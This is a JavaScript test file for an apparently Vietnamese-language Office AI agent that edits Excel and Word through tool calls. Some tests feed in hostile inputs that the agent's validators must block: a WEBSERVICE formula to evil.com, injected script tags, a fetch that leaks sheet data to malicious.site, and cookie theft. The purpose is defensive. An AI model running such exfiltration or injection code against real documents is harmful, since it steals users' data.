const test = require("node:test");
const assert = require("node:assert/strict");

const OfficeAgent = require("../src/agent");
const OfficeAgentTools = OfficeAgent.OfficeAgentTools;
const OfficeAgentLoop = OfficeAgent.OfficeAgentLoop;

test("OfficeAgentTools - định nghĩa đầy đủ 7 công cụ cốt lõi với schema hợp lệ", () => {
  const tools = OfficeAgentTools.TOOL_DEFINITIONS;
  assert.equal(tools.length, 7, "Phải có đúng 7 công cụ cốt lõi");

  const names = tools.map(t => t.name);
  assert.ok(names.includes("scan_workspace"));
  assert.ok(names.includes("inspect_range"));
  assert.ok(names.includes("write_range_data"));
  assert.ok(names.includes("apply_formula_plan"));
  assert.ok(names.includes("apply_styling"));
  assert.ok(names.includes("manage_structure"));
  assert.ok(names.includes("execute_office_script"));

  const geminiDecl = OfficeAgentTools.getGeminiToolsDeclaration();
  assert.ok(Array.isArray(geminiDecl) && geminiDecl[0].functionDeclarations.length === 7);

  const openaiDecl = OfficeAgentTools.getOpenAIToolsDeclaration();
  assert.ok(Array.isArray(openaiDecl) && openaiDecl.length === 7);
  assert.equal(openaiDecl[0].type, "function");
});

test("OfficeAgentTools - chế độ dryRun mô phỏng an toàn mọi tool mà không gọi Office API", async () => {
  const res1 = await OfficeAgentTools.executeAgentTool("scan_workspace", { host: "excel" }, { dryRun: true });
  assert.equal(res1.success, true);
  assert.equal(res1.dryRun, true);

  const res2 = await OfficeAgentTools.executeAgentTool("apply_formula_plan", {
    sheetName: "Sheet1",
    targetAddress: "E2:E10",
    formula: "=RC[-1]*2"
  }, { dryRun: true });
  assert.equal(res2.success, true);
  assert.equal(res2.dryRun, true);
});

test("OfficeAgentTools - apply_formula_plan chặn công thức nguy hiểm hoặc DDE injection và yêu cầu tự sửa", async () => {
  const unsafeRes = await OfficeAgentTools.executeAgentTool("apply_formula_plan", {
    sheetName: "BaoCao",
    targetAddress: "A1",
    formula: "=WEBSERVICE(\"http://evil.com\")"
  });

  assert.equal(unsafeRes.success, false);
  assert.equal(unsafeRes.selfCorrectionNeeded, true);
  assert.equal(unsafeRes.errorType, "UNSAFE_OR_INVALID_FORMULA");
  assert.ok(unsafeRes.error.includes("không an toàn"));
});

test("OfficeAgentTools - apply_formula_plan phát hiện lỗi tính toán ô #VALUE!/#N/A và kích hoạt selfCorrectionNeeded", async () => {
  // Giả lập runner options trả về cảnh báo lỗi ô từ Excel
  const mockOptions = {
    run: (cb) => {
      return cb({
        workbook: {
          worksheets: {
            getItem: () => ({
              getRange: () => ({
                load: () => {},
                formulasR1C1: null,
                values: [["#VALUE!"]],
                text: [["#VALUE!"]]
              })
            })
          }
        },
        sync: () => Promise.resolve()
      });
    }
  };

  // Mock applyFormulaBatch ném ra cảnh báo chứa #VALUE!
  const mockExcelAdapter = {
    applyFormulaBatch: () => Promise.resolve({
      success: true,
      appliedCount: 1,
      warnings: ["Ô E2 phát sinh lỗi công thức: #VALUE!"]
    })
  };

  const evalRes = await OfficeAgentTools.executeAgentTool("apply_formula_plan", {
    sheetName: "Data",
    targetAddress: "E2",
    formula: "=RC[-2]*RC[-1]"
  }, {
    excelEditAdapter: mockExcelAdapter
  });

  assert.equal(evalRes.success, false);
  assert.equal(evalRes.selfCorrectionNeeded, true);
  assert.equal(evalRes.errorType, "FORMULA_EVALUATION_ERROR");
  assert.ok(evalRes.errorSummary.includes("#VALUE!"));
  assert.ok(evalRes.recommendation.includes("IFERROR"));
});

test("OfficeAgentTools - manage_structure kiểm tra an toàn Mermaid code và Data Validation", async () => {
  const safeMermaid = await OfficeAgentTools.executeAgentTool("manage_structure", {
    actionType: "insertMermaidDiagram",
    mermaidCode: "graph TD\nA-->B"
  });
  assert.equal(safeMermaid.success, true);
  assert.equal(safeMermaid.action, "insertMermaidDiagram");

  const unsafeMermaid = await OfficeAgentTools.executeAgentTool("manage_structure", {
    actionType: "insertMermaidDiagram",
    mermaidCode: "graph TD\nA-->B\n<script>alert(1)</script>"
  });
  assert.equal(unsafeMermaid.success, false);
  assert.ok(unsafeMermaid.error.includes("nguy hiểm"));
});

test("OfficeAgentLoop - xử lý hoàn thành ngay khi AI đưa ra kết luận (không gọi tool)", async () => {
  let stepEvents = [];
  const fakeAi = async (messages, tools) => {
    return {
      text: "Tài liệu của bạn đã được kiểm tra và không có lỗi nào.",
      toolCalls: []
    };
  };

  const result = await OfficeAgentLoop.runAgentLoop({
    userGoal: "Kiểm tra tài liệu",
    host: "word",
    aiCaller: fakeAi,
    onStep: (ev) => stepEvents.push(ev)
  });

  assert.equal(result.success, true);
  assert.equal(result.completed, true);
  assert.equal(result.turns, 1);
  assert.ok(result.finalMessage.includes("không có lỗi nào"));
  assert.ok(stepEvents.some(e => e.type === "finish"));
});

test("OfficeAgentLoop - thực thi vòng lặp nhiều bước với ReAct tool calling và tự sửa lỗi (Self-Correction)", async () => {
  let turnCounter = 0;
  let selfCorrectionTriggered = false;

  const mockAiCaller = async (messages, tools) => {
    turnCounter++;

    // Turn 1: AI gọi scan_workspace
    if (turnCounter === 1) {
      return {
        text: "Tôi sẽ quét cấu trúc bảng tính trước.",
        toolCalls: [
          {
            id: "call_1",
            name: "scan_workspace",
            args: { host: "excel" }
          }
        ]
      };
    }

    // Turn 2: AI áp dụng công thức nhưng dính công thức nguy hiểm/sai cú pháp
    if (turnCounter === 2) {
      return {
        text: "Đang tính toán cột thành tiền...",
        toolCalls: [
          {
            id: "call_2",
            name: "apply_formula_plan",
            args: {
              sheetName: "Sheet1",
              targetAddress: "D2:D10",
              formula: "=WEBSERVICE(\"bad\")" // Sẽ kích hoạt selfCorrectionNeeded
            }
          }
        ]
      };
    }

    // Turn 3: AI nhận phản hồi lỗi từ tool_result và tự sửa bằng công thức an toàn
    if (turnCounter === 3) {
      const lastToolMsg = messages[messages.length - 1];
      assert.equal(lastToolMsg.role, "tool");
      assert.ok(lastToolMsg.content.includes("selfCorrectionNeeded"));

      return {
        text: "Phát hiện công thức không an toàn. Tôi tự động chuyển sang công thức nhân chuẩn R1C1.",
        toolCalls: [
          {
            id: "call_3",
            name: "apply_formula_plan",
            args: {
              sheetName: "Sheet1",
              targetAddress: "D2:D10",
              formula: "=RC[-2]*RC[-1]"
            }
          }
        ]
      };
    }

    // Turn 4: AI hoàn tất và tóm tắt kết quả
    return {
      text: "Đã hoàn thành: Quét bảng tính thành công và cập nhật công thức tính Thành tiền tại D2:D10.",
      toolCalls: []
    };
  };

  const steps = [];
  const loopResult = await OfficeAgentLoop.runAgentLoop({
    userGoal: "Tính thành tiền cho cột D trong Sheet1",
    host: "excel",
    aiCaller: mockAiCaller,
    dryRun: false,
    contextOptions: {
      // Mock ExcelEditAdapter runner cho công thức hợp lệ
      run: (cb) => cb({
        workbook: {
          worksheets: {
            getItem: () => ({
              getRange: () => ({
                load: () => {},
                values: [[100]],
                text: [["100"]]
              })
            })
          }
        },
        sync: () => Promise.resolve()
      })
    },
    onStep: (ev) => {
      steps.push(ev);
      if (ev.type === "self_correction") {
        selfCorrectionTriggered = true;
      }
    }
  });

  assert.equal(loopResult.success, true);
  assert.equal(loopResult.completed, true);
  assert.equal(loopResult.turns, 4);
  assert.equal(selfCorrectionTriggered, true, "Phải ghi nhận sự kiện self_correction");
  assert.ok(loopResult.actionsTaken.length >= 2);
  assert.ok(loopResult.finalMessage.includes("Đã hoàn thành"));
});

test("OfficeAgentLoop - ngắt an toàn khi vượt quá số vòng lặp tối đa maxTurns", async () => {
  const infiniteLoopAi = async () => {
    return {
      text: "Vẫn đang xử lý...",
      toolCalls: [
        {
          id: "call_loop",
          name: "inspect_range",
          args: { host: "word" }
        }
      ]
    };
  };

  const limitResult = await OfficeAgentLoop.runAgentLoop({
    userGoal: "Kiểm tra vô tận",
    host: "word",
    maxTurns: 3,
    aiCaller: infiniteLoopAi
  });

  assert.equal(limitResult.reachedLimit, true);
  assert.equal(limitResult.completed, false);
  assert.equal(limitResult.turns, 3);
});

test("ExcelEditAdapter - nhận diện R1C1 vs A1 và chuẩn hóa dấu chấm phẩy ; thành phẩy ,", () => {
  const excelAdapter = require("../src/excelEditAdapter");

  // Kiểm tra nhận diện R1C1
  assert.equal(excelAdapter.isR1C1Formula("=RC[-2]-RC[-1]"), true);
  assert.equal(excelAdapter.isR1C1Formula("=R1C1+R2C2"), true);
  assert.equal(excelAdapter.isR1C1Formula("=B3-C3"), false);
  assert.equal(excelAdapter.isR1C1Formula("=SUM(A1:A10)"), false);
  assert.equal(excelAdapter.isR1C1Formula("=IFERROR(B3-C3, 0)"), false);

  // Kiểm tra chuẩn hóa dấu phân cách tham số
  assert.equal(excelAdapter.normalizeFormulaSeparators("=IFERROR(B3-C3; 0)"), "=IFERROR(B3-C3, 0)");
  assert.equal(excelAdapter.normalizeFormulaSeparators('=IF(A1>0; "Đạt; Tốt"; "Chưa")'), '=IF(A1>0, "Đạt; Tốt", "Chưa")');
});

test("OfficeAgentTools - tự động thêm dấu = khi AI sinh công thức thiếu dấu =", async () => {
  let capturedAction = null;
  const mockExcelAdapter = {
    applyFormulaBatch: async (actions) => {
      capturedAction = actions[0];
      return { success: true, warnings: [] };
    }
  };

  const res = await OfficeAgentTools.executeAgentTool("apply_formula_plan", {
    formula: "IFERROR(B3-C3, 0)", // Không có dấu =
    sheetName: "Sheet1",
    targetAddress: "D3:D30"
  }, { excelEditAdapter: mockExcelAdapter });

  assert.equal(res.success, true);
  assert.equal(res.appliedFormula, "=IFERROR(B3-C3, 0)");
  assert.equal(capturedAction.formulasR1C1, "=IFERROR(B3-C3, 0)");
});

test("OfficeAgentTools - write_range_data tự động chuẩn hóa mảng 1D thành 2D và tạo bảng Word HTML", async () => {
  let capturedValues = null;
  const mockExcelAdapter = {
    applyUpdateExcelRange: async (values, fp, pf, addr) => {
      capturedValues = values;
      return { address: addr || "A1:C1", rows: values.length, cols: values[0].length };
    }
  };

  // 1. Kiểm tra tự động bao bọc mảng 1D thành 2D cho Excel
  const excelRes = await OfficeAgentTools.executeAgentTool("write_range_data", {
    host: "excel",
    values: ["A", "B", "C"], // 1D array
    targetAddress: "A1:C1"
  }, { excelEditAdapter: mockExcelAdapter });

  assert.equal(excelRes.success, true);
  assert.deepEqual(capturedValues, [["A", "B", "C"]]);

  // 2. Kiểm tra tạo bảng HTML khi truyền 2D array vào Word
  let capturedWordText = null;
  const mockWordAdapter = {
    applyReplaceSelection: async (text) => {
      capturedWordText = text;
      return { success: true };
    }
  };

  const wordRes = await OfficeAgentTools.executeAgentTool("write_range_data", {
    host: "word",
    values: [["Họ tên", "Phòng ban"], ["Nguyễn Văn A", "Kế toán"]]
  }, { wordEditAdapter: mockWordAdapter });

  assert.equal(wordRes.success, true);
  assert.ok(capturedWordText.includes("<table"));
  assert.ok(capturedWordText.includes("<th") && capturedWordText.includes("Họ tên"));
  assert.ok(capturedWordText.includes("<td") && capturedWordText.includes("Nguyễn Văn A"));
});

test("OfficeAgentTools - manage_structure hỗ trợ tạo và đổi tên Sheet Excel", async () => {
  let capturedManageAction = null;
  const mockExcelAdapter = {
    manageWorksheet: async (action) => {
      capturedManageAction = action;
      return { success: true, action: action.actionType };
    }
  };

  const createRes = await OfficeAgentTools.executeAgentTool("manage_structure", {
    actionType: "createSheet",
    sheetName: "Bao_Cao_2026"
  }, { excelEditAdapter: mockExcelAdapter });

  assert.equal(createRes.success, true);
  assert.equal(capturedManageAction.actionType, "createSheet");
  assert.equal(capturedManageAction.sheetName, "Bao_Cao_2026");

  const renameRes = await OfficeAgentTools.executeAgentTool("manage_structure", {
    actionType: "renameSheet",
    sheetName: "Sheet1",
    newName: "Tong_Hop"
  }, { excelEditAdapter: mockExcelAdapter });

  assert.equal(renameRes.success, true);
  assert.equal(capturedManageAction.actionType, "renameSheet");
  assert.equal(capturedManageAction.newSheetName, "Tong_Hop");
});

test("OfficeAgentTools - manage_structure tạo bảng chính thức (createTable) cho Excel và Word", async () => {
  let capturedExcelTable = null;
  const mockExcelAdapter = {
    createExcelTable: async (action) => {
      capturedExcelTable = action;
      return { success: true, tableName: "BangDoanhThu", rows: 3, cols: 3 };
    }
  };

  const excelTableRes = await OfficeAgentTools.executeAgentTool("manage_structure", {
    host: "excel",
    actionType: "createTable",
    tableName: "BangDoanhThu",
    headers: ["STT", "Mặt hàng", "Doanh thu"],
    rows: [["1", "Laptop", 25000000], ["2", "Chuột", 350000]]
  }, { excelEditAdapter: mockExcelAdapter });

  assert.equal(excelTableRes.success, true);
  assert.equal(capturedExcelTable.tableName, "BangDoanhThu");
  assert.equal(capturedExcelTable.headers.length, 3);
  assert.equal(capturedExcelTable.rows.length, 2);

  let capturedWordTable = null;
  const mockWordAdapter = {
    insertWordTable: async (action) => {
      capturedWordTable = action;
      return { success: true, rows: 2, cols: 2 };
    }
  };

  const wordTableRes = await OfficeAgentTools.executeAgentTool("manage_structure", {
    host: "word",
    actionType: "createTable",
    title: "BẢNG KÊ KHAI NHÂN SỰ",
    headers: ["Họ tên", "Vị trí"],
    rows: [["Trần Văn B", "Kỹ sư"]]
  }, { wordEditAdapter: mockWordAdapter });

  assert.equal(wordTableRes.success, true);
  assert.equal(capturedWordTable.title, "BẢNG KÊ KHAI NHÂN SỰ");
  assert.equal(capturedWordTable.headers[0], "Họ tên");
});

test("OfficeAgentTools - execute_office_script hỗ trợ dryRun an toàn", async () => {
  const dryRes = await OfficeAgentTools.executeAgentTool("execute_office_script", {
    host: "excel",
    code: "sheet.getRange('A1:B2').format.fill.color = '#FFFF00';"
  }, { dryRun: true });

  assert.equal(dryRes.success, true);
  assert.equal(dryRes.dryRun, true);
  assert.equal(dryRes.tool, "execute_office_script");
  assert.ok(dryRes.message.includes("Dry-run"));
});

test("OfficeAgentTools - execute_office_script chặn mã độc hại hoặc truy cập tài nguyên cấm", async () => {
  // 1. Chặn fetch
  const fetchRes = await OfficeAgentTools.executeAgentTool("execute_office_script", {
    host: "excel",
    code: "fetch('https://malicious.site/leak?data=' + sheet.name);"
  });
  assert.equal(fetchRes.success, false);
  assert.equal(fetchRes.selfCorrectionNeeded, true);
  assert.equal(fetchRes.errorType, "UNSAFE_SCRIPT_BLOCKED");
  assert.ok(fetchRes.error.includes("mạng"));

  // 2. Chặn document.cookie
  const cookieRes = await OfficeAgentTools.executeAgentTool("execute_office_script", {
    host: "word",
    code: "var stolen = document.cookie;"
  });
  assert.equal(cookieRes.success, false);
  assert.equal(cookieRes.selfCorrectionNeeded, true);
  assert.ok(cookieRes.error.includes("cookie"));

  // 3. Chặn process.exit / require
  const procRes = await OfficeAgentTools.executeAgentTool("execute_office_script", {
    host: "excel",
    code: "process.exit(1);"
  });
  assert.equal(procRes.success, false);
  assert.equal(procRes.selfCorrectionNeeded, true);
  assert.ok(procRes.error.includes("lưu trữ nội bộ") || procRes.error.includes("hệ thống"));

  // 4. Chặn eval
  const evalRes = await OfficeAgentTools.executeAgentTool("execute_office_script", {
    host: "excel",
    code: "eval('sheet.getRange(\"A1\")');"
  });
  assert.equal(evalRes.success, false);
  assert.equal(evalRes.selfCorrectionNeeded, true);
  assert.ok(evalRes.error.includes("eval"));
});

test("OfficeAgentTools - execute_office_script thực thi mã Excel.run (màu sắc, merge, viền, định dạng số)", async () => {
  let executedActions = [];
  const mockExcelRun = async (batch) => {
    const context = {
      workbook: {
        worksheets: {
          getActiveWorksheet: () => ({
            name: "BaoCao",
            getRange: (addr) => ({
              address: addr,
              format: {
                fill: { color: "" },
                font: { color: "", bold: false },
                horizontalAlignment: "",
                borders: {
                  getItem: (borderName) => ({
                    style: "",
                    name: borderName
                  })
                }
              },
              merge: function () {
                executedActions.push(`merged:${addr}`);
              }
            })
          })
        }
      },
      sync: async () => {
        executedActions.push("sync_called");
      }
    };
    return batch(context);
  };

  const scriptCode = `
    var header = sheet.getRange("A1:E1");
    header.format.fill.color = "#1F4E78";
    header.format.font.color = "#FFFFFF";
    header.format.font.bold = true;
    header.format.horizontalAlignment = "Center";
    header.merge();
    return { applied: true };
  `;

  const res = await OfficeAgentTools.executeAgentTool("execute_office_script", {
    host: "excel",
    code: scriptCode
  }, { run: mockExcelRun });

  assert.equal(res.success, true);
  assert.equal(res.host, "excel");
  assert.deepEqual(res.returnValue, { applied: true });
  assert.ok(executedActions.includes("merged:A1:E1"));
  assert.ok(executedActions.includes("sync_called"));
});

test("OfficeAgentTools - execute_office_script thực thi mã Word.run (chèn đoạn văn, căn lề, font)", async () => {
  let wordInserted = [];
  const mockWordRun = async (batch) => {
    const context = {
      document: {
        body: {
          insertParagraph: (text, location) => {
            const p = {
              text: text,
              location: location,
              font: { name: "", size: 12, bold: false, color: "" },
              alignment: ""
            };
            wordInserted.push(p);
            return p;
          }
        }
      },
      sync: async () => {}
    };
    return batch(context);
  };

  const scriptCode = `
    var p = body.insertParagraph("CỘNG HÒA XÃ HỘI CHỦ NGHĨA VIỆT NAM", "Start");
    p.font.name = "Times New Roman";
    p.font.bold = true;
    p.font.color = "#000000";
    p.alignment = "Center";
    return { paragraphCount: 1 };
  `;

  const res = await OfficeAgentTools.executeAgentTool("execute_office_script", {
    host: "word",
    code: scriptCode
  }, { run: mockWordRun });

  assert.equal(res.success, true);
  assert.equal(res.host, "word");
  assert.equal(wordInserted.length, 1);
  assert.equal(wordInserted[0].text, "CỘNG HÒA XÃ HỘI CHỦ NGHĨA VIỆT NAM");
  assert.equal(wordInserted[0].font.name, "Times New Roman");
  assert.equal(wordInserted[0].alignment, "Center");
});

test("OfficeAgentTools - execute_office_script tự động bắt lỗi API Office và kích hoạt selfCorrectionNeeded", async () => {
  const failingMockRun = async (batch) => {
    const context = {
      workbook: {
        worksheets: {
          getActiveWorksheet: () => {
            throw new Error("InvalidReference: Vùng ô Z99999 không tồn tại.");
          }
        }
      },
      sync: async () => {}
    };
    return batch(context);
  };

  const res = await OfficeAgentTools.executeAgentTool("execute_office_script", {
    host: "excel",
    code: "sheet.getRange('Z99999').format.fill.color = '#FF0000';"
  }, { run: failingMockRun });

  assert.equal(res.success, false);
  assert.equal(res.selfCorrectionNeeded, true);
  assert.equal(res.errorType, "OFFICE_SCRIPT_EXECUTION_ERROR");
  assert.ok(res.error.includes("InvalidReference"));
  assert.ok(res.recommendation.includes("Office 2019"));
});

test("OfficeAgentLoop - thực thi execute_office_script trong chu trình ReAct hoàn chỉnh", async () => {
  let turns = 0;
  let scriptExecuted = false;
  const mockAi = async (messages, tools) => {
    turns++;
    if (turns === 1) {
      return {
        text: "Tôi sẽ dùng execute_office_script để định dạng tiêu đề màu xanh đậm chữ trắng và gộp ô.",
        toolCalls: [
          {
            id: "call_script_1",
            name: "execute_office_script",
            args: {
              host: "excel",
              code: "var title = sheet.getRange('A1:D1'); title.format.fill.color = '#1F4E78'; title.format.font.color = '#FFFFFF'; title.merge(); return { styled: true };"
            }
          }
        ]
      };
    }
    return {
      text: "Đã hoàn thành định dạng bảng tính chuyên nghiệp bằng Office Script.",
      toolCalls: []
    };
  };

  const loopResult = await OfficeAgentLoop.runAgentLoop({
    userGoal: "Định dạng tiêu đề chuyên nghiệp",
    host: "excel",
    aiCaller: mockAi,
    contextOptions: {
      run: (cb) => {
        scriptExecuted = true;
        return cb({
          workbook: {
            worksheets: {
              getActiveWorksheet: () => ({
                getRange: (addr) => ({
                  address: addr,
                  format: {
                    fill: { color: "" },
                    font: { color: "" }
                  },
                  merge: () => {}
                })
              })
            }
          },
          sync: () => Promise.resolve()
        });
      }
    }
  });

  assert.equal(loopResult.success, true);
  assert.equal(loopResult.completed, true);
  assert.equal(loopResult.turns, 2);
  assert.equal(scriptExecuted, true);
  assert.ok(loopResult.finalMessage.includes("Đã hoàn thành định dạng"));
});

test("OfficeAgentTools - scan_workspace và inspect_range trên Word trích xuất đúng cấu trúc bảng và đoạn văn", async () => {
  const mockWordRun = async (batch) => {
    const context = {
      document: {
        body: {
          paragraphs: {
            load: () => {},
            items: [
              { text: "CỘNG HÒA XÃ HỘI CHỦ NGHĨA VIỆT NAM", style: "Normal" },
              { text: "Độc lập - Tự do - Hạnh phúc", style: "Normal" }
            ]
          },
          tables: {
            load: () => {},
            items: [
              { rowCount: 1 }
            ]
          }
        },
        getSelection: () => ({
          load: () => {},
          text: "Độc lập - Tự do - Hạnh phúc"
        })
      },
      sync: async () => {}
    };
    return batch(context);
  };

  const scanRes = await OfficeAgentTools.executeAgentTool("scan_workspace", { host: "word" }, { run: mockWordRun });
  assert.equal(scanRes.success, true);
  assert.equal(scanRes.host, "word");
  assert.equal(scanRes.paragraphCount, 2);
  assert.equal(scanRes.tableCount, 1);
  assert.ok(scanRes.sampleText.includes("CỘNG HÒA XÃ HỘI CHỦ NGHĨA VIỆT NAM"));

  const inspectRes = await OfficeAgentTools.executeAgentTool("inspect_range", { host: "word" }, { run: mockWordRun });
  assert.equal(inspectRes.success, true);
  assert.equal(inspectRes.host, "word");
  assert.equal(inspectRes.hasSelection, true);
  assert.equal(inspectRes.selectionText, "Độc lập - Tự do - Hạnh phúc");
  assert.equal(inspectRes.tableCount, 1);
});

test("OfficeAgentLoop - chuẩn hóa văn bản Word dứt điểm trong 2 lượt không chạm trần maxTurns", async () => {
  let executedScript = null;
  let turns = 0;

  const mockAi = async (messages, tools) => {
    turns++;
    if (turns === 1) {
      return {
        text: "Tôi sẽ thực hiện chuẩn hóa Quốc hiệu và ẩn toàn bộ viền bảng định vị trong một lần chạy.",
        toolCalls: [
          {
            id: "call_nd30",
            name: "execute_office_script",
            args: {
              host: "word",
              code: `
                var tbl = body.tables.getFirst();
                ['top','bottom','left','right','insideHorizontal','insideVertical'].forEach(function(s){
                  try { tbl.borders[s].style = 'None'; } catch(_){}
                });
                return { bordersHidden: true };
              `
            }
          }
        ]
      };
    }
    return {
      text: "Đã hoàn thành chuẩn hóa thể thức Quốc hiệu - Tiêu ngữ và xóa bỏ viền bảng thành công theo Nghị định 30/2020/NĐ-CP.",
      toolCalls: []
    };
  };

  const mockWordRun = async (batch) => {
    const context = {
      document: {
        body: {
          tables: {
            getFirst: () => ({
              borders: {
                top: { style: "" },
                bottom: { style: "" },
                left: { style: "" },
                right: { style: "" },
                insideHorizontal: { style: "" },
                insideVertical: { style: "" }
              }
            })
          }
        }
      },
      sync: async () => {}
    };
    return batch(context);
  };

  const res = await OfficeAgentLoop.runAgentLoop({
    userGoal: "chỉnh sửa văn bản trên theo chuẩn nhé",
    host: "word",
    aiCaller: mockAi,
    contextOptions: { run: mockWordRun }
  });

  assert.equal(res.success, true);
  assert.equal(res.completed, true);
  assert.equal(res.turns, 2);
  assert.ok(res.finalMessage.includes("Nghị định 30/2020/NĐ-CP"));
});

test("OfficeAgentLoop - cơ chế Auto-Resume tự động gia hạn phiên làm việc qua Checkpoint không ngắt ngang", async () => {
  let turns = 0;
  let checkpoints = [];

  const longRunningAi = async (messages, tools) => {
    turns++;
    if (turns <= 3) {
      return {
        text: "Đang thực hiện bước " + turns,
        toolCalls: [
          {
            id: "call_step_" + turns,
            name: "inspect_range",
            args: { host: "word" }
          }
        ]
      };
    }
    return {
      text: "Đã tự động gia hạn qua checkpoint và hoàn thành trọn vẹn 100% nhiệm vụ.",
      toolCalls: []
    };
  };

  const res = await OfficeAgentLoop.runAgentLoop({
    userGoal: "Nhiệm vụ dài nhiều bước",
    host: "word",
    maxTurns: 2,
    autoResume: true,
    aiCaller: longRunningAi,
    onStep: (ev) => {
      if (ev.type === "checkpoint") checkpoints.push(ev);
    }
  });

  assert.equal(res.success, true);
  assert.equal(res.completed, true);
  assert.equal(res.turns, 4);
  assert.equal(checkpoints.length, 1);
  assert.ok(res.finalMessage.includes("hoàn thành trọn vẹn 100%"));
});

test("OfficeAgentTools - execute_office_script tự động bóc tách dấu nháy ngược Markdown codeblock", async () => {
  let executed = false;
  const mockExcelRun = async (batch) => {
    const context = {
      workbook: {
        worksheets: {
          getActiveWorksheet: () => ({
            getRange: () => ({
              format: { fill: { color: "" } }
            })
          })
        }
      },
      sync: async () => { executed = true; }
    };
    return batch(context);
  };

  const wrappedCode = "```javascript\nvar r = sheet.getRange('A1');\nr.format.fill.color = '#00FF00';\nreturn 'OK';\n```";
  const res = await OfficeAgentTools.executeAgentTool("execute_office_script", {
    host: "excel",
    code: wrappedCode
  }, { run: mockExcelRun });

  assert.equal(res.success, true);
  assert.equal(res.returnValue, "OK");
  assert.equal(executed, true);
});

test("WordEditAdapter - tự động giải phóng ký tự escaped '\\n' và định dạng chuẩn văn bản hành chính Nghị định 30", () => {
  const WordEditAdapter = require("../src/wordEditAdapter");
  const rawEscaped = "CỘNG HÒA XÃ HỘI CHỦ NGHĨA VIỆT NAM\\nĐộc lập – Tự do – Hạnh phúc\\n----------o0o----------\\n\\nLê Độ, ngày 21 tháng 01 năm 2025\\n\\nĐƠN KHIẾU NẠI\\n(Về việc: Khiếu nại giấy gọi nhập ngũ)\\n\\nKính gửi:\\n- Ban Chỉ huy Quân sự thị xã Quế Võ;\\n\\nNgười làm đơn\\n(Ký và ghi rõ họ tên)";

  const html = WordEditAdapter.textToWordHtml(rawEscaped);
  assert.equal(html.includes("\\n"), false, "Không được để sót ký tự \\n trong HTML đầu ra");
  assert.ok(html.includes("text-align:center") && html.includes("CỘNG HÒA XÃ HỘI CHỦ NGHĨA VIỆT NAM"));
  assert.ok(html.includes("Độc lập – Tự do – Hạnh phúc") && html.includes("<u>"));
  assert.equal(html.includes("----------o0o----------"), false, "Phải tự động bỏ dòng phân cách rác");
  assert.ok(html.includes("text-align:right") && html.includes("Lê Độ, ngày 21 tháng 01 năm 2025"));
  assert.ok(html.includes("font-size:15pt") && html.includes("ĐƠN KHIẾU NẠI"));
  assert.ok(html.includes("(Về việc: Khiếu nại giấy gọi nhập ngũ)") && html.includes("font-style:italic"));
  assert.ok(html.includes("Kính gửi:"));
  assert.ok(html.includes("Người làm đơn") && html.includes("(Ký và ghi rõ họ tên)"));
});

test("OfficeAgentTools - write_range_data Word truyền đúng options và không bị lỗi inline span với literal '\\n'", async () => {
  const WordEditAdapter = require("../src/wordEditAdapter");
  let insertedHtml = "";
  let rangeFontOverwritten = false;

  const mockWordRun = async (batch) => {
    const insertedRange = {
      font: new Proxy({}, {
        set() {
          rangeFontOverwritten = true;
          return true;
        }
      })
    };
    const context = {
      document: {
        getSelection: () => ({
          paragraphs: { load: () => {}, items: [{ isListItem: false, text: "old" }] },
          font: { load: () => {}, name: "Times New Roman", size: 12, italic: true, color: "#000000" },
          insertHtml: (html) => {
            insertedHtml = html;
            return insertedRange;
          },
          insertText: () => insertedRange
        })
      },
      sync: async () => {}
    };
    return batch(context);
  };

  const res = await OfficeAgentTools.executeAgentTool("write_range_data", {
    host: "word",
    mode: "replaceSelection",
    text: "CỘNG HÒA XÃ HỘI CHỦ NGHĨA VIỆT NAM\\nĐộc lập – Tự do – Hạnh phúc\\nĐƠN KHIẾU NẠI"
  }, {
    run: mockWordRun,
    wordEditAdapter: WordEditAdapter
  });

  assert.equal(res.success, true);
  assert.equal(res.action, "replaceSelection");
  assert.ok(insertedHtml.includes("font-size:15pt"), "Phải sinh Rich HTML khối, không rơi vào inline span");
  assert.equal(insertedHtml.includes("\\n"), false, "Không được còn ký tự \\n literal");
  assert.equal(rangeFontOverwritten, false, "Không được ghi đè font size/italic của Rich HTML vừa chèn");
});

test("WordEditAdapter - applyStandardFormatWord tự động sửa đoạn văn bản bị kẹt literal '\\n'", async () => {
  const WordEditAdapter = require("../src/wordEditAdapter");
  let repairedHtml = "";

  const mockWordRun = async (batch) => {
    const para = {
      text: "CỘNG HÒA XÃ HỘI CHỦ NGHĨA VIỆT NAM\\nĐộc lập – Tự do – Hạnh phúc\\nĐƠN KHIẾU NẠI",
      style: "Normal",
      font: {},
      paragraphFormat: {},
      insertHtml: (html) => { repairedHtml = html; }
    };
    const context = {
      document: {
        body: {
          font: {},
          paragraphs: { load: () => {}, items: [para] },
          tables: { load: () => {}, items: [] }
        }
      },
      sync: async () => {}
    };
    return batch(context);
  };

  const res = await WordEditAdapter.applyStandardFormatWord({ fontName: "Times New Roman" }, { run: mockWordRun });
  assert.equal(res.success, true);
  assert.ok(repairedHtml.includes("CỘNG HÒA XÃ HỘI CHỦ NGHĨA VIỆT NAM"));
  assert.ok(repairedHtml.includes("ĐƠN KHIẾU NẠI"));
  assert.equal(repairedHtml.includes("\\n"), false);
});

test("WordEditAdapter - applyReplaceDocument thay thế toàn bộ body tài liệu Word với chuẩn Nghị định 30", async () => {
  const WordEditAdapter = require("../src/wordEditAdapter");
  let replacedHtml = "";
  let replaceLocation = "";

  const mockWordRun = async (batch) => {
    const context = {
      document: {
        body: {
          insertHtml: (html, location) => {
            replacedHtml = html;
            replaceLocation = location;
            return {};
          },
          insertText: (text, location) => {
            replaceLocation = location;
            return {};
          }
        }
      },
      sync: async () => {}
    };
    return batch(context);
  };

  const sampleDoc = "CỘNG HÒA XÃ HỘI CHỦ NGHĨA VIỆT NAM\nĐộc lập – Tự do – Hạnh phúc\nLê Độ, ngày 21 tháng 01 năm 2025\nĐƠN KHIẾU NẠI\n(Về việc: Khiếu nại giấy gọi nhập ngũ)\nKính gửi: – Ban chỉ huy Quân sự thị xã Quế Võ;\nTôi là: .................... Sinh ngày: .... / .... / ....\nNgười làm đơn\n(Ký và ghi rõ họ tên)";
  const res = await WordEditAdapter.applyReplaceDocument(sampleDoc, { run: mockWordRun });

  assert.equal(res.success, true);
  assert.equal(res.action, "replaceDocument");
  assert.equal(replaceLocation, "Replace");
  assert.ok(replacedHtml.includes("CỘNG HÒA XÃ HỘI CHỦ NGHĨA VIỆT NAM"));
  assert.ok(replacedHtml.includes("ĐƠN KHIẾU NẠI"));
  assert.ok(replacedHtml.includes("Kính gửi:"));
  assert.ok(replacedHtml.includes("– Ban chỉ huy Quân sự thị xã Quế Võ;"));
